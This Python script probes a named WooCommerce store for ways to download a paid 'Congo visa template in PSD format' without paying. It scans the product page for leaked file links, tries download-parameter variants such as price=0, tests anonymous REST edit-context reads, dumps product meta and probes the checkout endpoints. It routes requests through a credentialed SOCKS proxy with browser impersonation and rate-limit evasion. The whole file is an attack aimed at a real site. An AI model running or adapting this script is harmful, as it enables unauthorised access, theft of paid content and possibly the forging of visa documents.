#!/usr/bin/env python3
"""
woo_recon.py —— 付费产品的下载地址泄漏点排查

测点：
  A. 产品页 HTML 里是否残留 dropbox / .psd 链接
  B. ?download_free_product 的各种变体
  C. wp/v2/product?context=edit 是否可匿名读
  D. 产品 meta 里 downloadable_files 是否存在
  E. 结账 / 支付回调面
"""
import json
import re
import sys
import time

import curl_cffi

PROXY = ("socks5h://06H2R56MEIQUBCGTIHKTJIET280DBTRU9Q2LQ5IIV7NK21PLUNJJU27EDS"
         ":x@crisp.bringyour.com:7171")
BASE = "https://mytempl.cc"
PAID_ID = 131187
PAID_SLUG = "congo-visa-template-in-psd-format-2026-present"


def slow(s, url, tries=4, **kw):
    for i in range(tries):
        try:
            r = s.get(url, timeout=60, **kw)
            if r.status_code == 429:
                time.sleep(6 + i * 6); continue
            return r
        except Exception:
            time.sleep(3)
    return None


def main():
    s = curl_cffi.Session(proxy=PROXY, impersonate="chrome")

    print("### A. 付费产品页 HTML")
    r = slow(s, f"{BASE}/{PAID_SLUG}/")
    if r:
        h = r.text
        print(f"  status={r.status_code} len={len(h)}")
        for pat in [r"dropbox", r"\.psd", r"\.zip", r"download", r"downloadable"]:
            n = len(re.findall(pat, h, re.I))
            print(f"  '{pat}' -> {n}")
        for m in re.finditer(r"https?://[^\s\"'<>]*(?:dropbox|\.psd|\.zip)[^\s\"'<>]*", h, re.I):
            print("    LINK:", m.group(0)[:120])

    print("\n### B. download 参数变体")
    for q in [f"download_free_product={PAID_ID}",
              f"download_free_product={PAID_ID}&free=1",
              f"download_free_product={PAID_ID}&price=0",
              f"download={PAID_ID}", f"download_file={PAID_ID}",
              f"download_product={PAID_ID}", f"free_download={PAID_ID}",
              f"dl={PAID_ID}"]:
        rr = slow(s, f"{BASE}/?{q}", allow_redirects=False)
        if rr:
            loc = rr.headers.get("location") or ""
            print(f"  {q:42s} [{rr.status_code}] {loc[:80]}")
        time.sleep(1)

    print("\n### C. REST context=edit")
    for ctx in ["view", "edit", "embed"]:
        rr = slow(s, f"{BASE}/wp-json/wp/v2/product/{PAID_ID}?context={ctx}")
        if rr:
            print(f"  context={ctx:6s} -> {rr.status_code}  {rr.text[:120]}")
        time.sleep(1)

    print("\n### D. meta 全量")
    rr = slow(s, f"{BASE}/wp-json/wp/v2/product/{PAID_ID}")
    if rr and rr.status_code == 200:
        j = rr.json()
        print("  meta:", json.dumps(j.get("meta"), ensure_ascii=False)[:400])
        print("  content 长度:", len(j.get("content", {}).get("rendered", "")))
        body = j.get("content", {}).get("rendered", "")
        for pat in [r"dropbox", r"\.psd", r"\.zip"]:
            print(f"  content '{pat}' -> {len(re.findall(pat, body, re.I))}")

    print("\n### E. 结账/支付面")
    for ep in ["/wp-json/wc/store/cart", "/wp-json/wc/store/checkout",
               "/?pagename=checkout", "/checkout/"]:
        rr = slow(s, BASE + ep)
        if rr:
            print(f"  {ep:34s} [{rr.status_code}] len={len(rr.text)}")
        time.sleep(0.8)


if __name__ == "__main__":
    main()